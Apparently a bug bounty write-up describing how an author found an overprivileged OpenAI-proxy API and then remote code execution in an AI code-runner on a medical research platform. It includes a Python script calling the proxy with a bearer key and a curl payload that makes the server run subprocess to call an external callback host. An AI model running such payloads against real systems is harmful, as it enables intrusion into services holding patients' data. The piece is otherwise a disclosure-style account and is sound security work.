# Overprivileged API and Remote Code Execution (RCE)

- **Source URL:** https://medium.com/@rkvb/overprivileged-api-and-remote-code-execution-rce-0fa5e52b022d?source=rss------bug_bounty-5
- **Fetched from:** https://medium.com/feed/@rkvb
- **Fetched:** 2026-12-10
- **Channel:** @dailybountywriteup
- **Telegram message:**  (id 9252)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
### Introduction

I initially wanted to title this blog **“Overprivileged API to RCE”**, but correlation does not imply causation. This case is a prime example of that phrase in action. Let’s dive in.

### Context

The target of my testing was a platform designed to assist medical researchers in surveying and engaging with study participants. The platform allowed researchers to integrate AI into their apps, with the AI having access to patients’ medical information to provide more relevant responses.

### Overprivileged API

#### Discovery Process

Since I had previously discovered vulnerabilities in this platform, I was already familiar with its functionality. When I noticed the option to integrate AI, I knew that would be my next focus.

I started by testing the AI interactions. After sending a message, I inspected the request in the network tab (real ones use the network tab instead of Burp Suite). I quickly realized that the platform was using OpenAI’s ChatGPT API. However, the requests were being sent to an unexpected URL:

**https://xwk……lambda-url.us-east-1.on.aws/**

A few oddities stood out immediately:

1. Instead of sending requests to https://api.openai.com, the platform was using a Lambda function as a proxy middleware.
2. A new bearer token was generated each time a user logged in to make requests to the AI. Initially, I suspected an API key leak, but the token didn’t work with standard OpenAI API endpoints — only with this specific Lambda server.
3. The API endpoints mirrored OpenAI’s but lacked the /v1 prefix. For example, requests were sent to chat/completions instead of /v1/chat/completions.

Given what I had observed, I decided to test the API directly. Since the endpoint names were identical to OpenAI’s, I automated my tests using Python.

### Testing API Access

I wrote a script to interact with the API and test various functionalities:

import openai

import requests

API\_KEY = "44da8e2934a2ddb20bf7020c16c33743" # change this

headers = {

"Authorization": f"Bearer {API\_KEY}",

"Content-Type": "application/json"

}

BASE\_URL = "https://xwk...........lambda-url.us-east-1.on.aws"

# 1. Test Completions API

completion\_data = {

"model": "gpt-3.5-turbo-instruct",

"prompt": "Tell me a joke.",

"max\_tokens": 50

}

completion\_response = requests.post(f"{BASE\_URL}/completions", headers=headers, json=completion\_data)

# 2. Test Chat Completions API (GPT-4)

chat\_data = {

"model": "gpt-4",

"messages": \[{"role": "system", "content": "This is a test messsage."},

{"role": "user", "content": "What is the capital of France?"}\]

}

chat\_response = requests.post(f"{BASE\_URL}/chat/completions", headers=headers, json=chat\_data)

# 3. Test Embeddings API

embedding\_data = {

"model": "text-embedding-ada-002",

"input": "It Works!"

}

embedding\_response = requests.post(f"{BASE\_URL}/embeddings", headers=headers, json=embedding\_data)

# 4. Test Image Generation (DALL·E)

image\_data = {

"model": "dall-e-2",

"prompt": "A futuristic city with flying cars",

"n": 1,

"size": "1024x1024"

}

image\_response = requests.post(f"{BASE\_URL}/images/generations", headers=headers, json=image\_data)

# 5. Test Moderation API

moderation\_data = {

"input": "I want to harm someone."

}

moderation\_response = requests.post(f"{BASE\_URL}/moderations", headers=headers, json=moderation\_data)

# 6. Test Speech-to-Text (Whisper) \[Requires Audio File\]

audio\_file\_path = "test\_audio.mp3"

try:

with open(audio\_file\_path, "rb") as audio\_file:

audio\_response = requests.post(

f"{BASE\_URL}/audio/transcriptions",

headers={"Authorization": f"Bearer {API\_KEY}"},

files={"file": audio\_file},

data={"model": "whisper-1"}

)

except FileNotFoundError:

audio\_response = {"error": "No test audio file found"}

# Print Results

print("Completions Response:", completion\_response.json())

print("Chat Completions Response:", chat\_response.json())

print("Embeddings Response:", embedding\_response.json())

print("Image Generation Response:", image\_response.json())

print("Moderation Response:", moderation\_response.json())

print("Audio Transcription Response:", audio\_response.json() if isinstance(audio\_response, requests.Response) else audio\_response)API\_KEY = "\<REDACTED>"

#### Results

All API requests were successful, confirming that the integration allowed access to functionalities beyond what a normal user should have.

At this point, I attempted to escalate privileges further by testing for write permissions but unfortunately, I did not have them.

### Remote Code Execution (RCE)

### Discovery Process

Next, I moved on to testing the mobile app since the same functions were being used there as well, intercepting requests with **HTTP Toolkit**. I revisited the AI integration and repeatedly prompted the AI with variations of **“generate a picture of a futuristic car.”**

Unexpectedly, instead of returning an image, the AI generated a **graph that resembled a car**. Graphs, i believe were normally generated to Visualize patient data, so it ended up plotting the car on a graph.

Because I was intercepting requests, I saw that this request was sent to a completely different Lambda function:

**https://rbb……lambda-url.us-east-1.on.aws/**

### Exploiting the Vulnerability

At this point, it became clear that the AI was generating code to run and passing it to this server for execution. Given that it was a Python-based execution environment, direct system command execution wouldn’t work. Instead, I tested whether I could import libraries and make external requests.

I crafted a payload to test remote code execution:

curl -X POST "https://rbb……lambda-url.us-east-1.on.aws/" \

-H "Accept: \*/\*" \

-H "Authorization: Bearer \<REDACTED>" \

-H "Content-Type: application/json" \

--data-raw '{

"code": "import subprocess; subprocess.call(\[\"curl\", \"-X\", \"GET\", \"edv3rz3d44ofsnu1y.oastify.com\"\])"

}'

#### Results

This triggered a **ping on my server**, confirming that **Remote Code Execution (RCE) was possible**.

I stopped testing after this confirmation, as further exploitation was unnecessary to prove the severity of the issue.

### Conclusion

While the overprivileged API didn’t directly lead to the Remote Code Execution (RCE) vulnerability, it served as a gateway that allowed further exploration into a poorly secured part of the platform.

The key takeaways:

- **Understand the full scope**: Always examine how various components of a system interact. A simple vulnerability can lead to more critical flaws when combined with others.
- **Follow the data flow**: Look at how information moves through the system, especially between external services and internal components. You might uncover hidden attack vectors.
- **Proper sandboxing is crucial.** Allowing unverified code execution can lead to severe security risks.

This was a fun and rewarding hunt. Until next time. happy hacking!
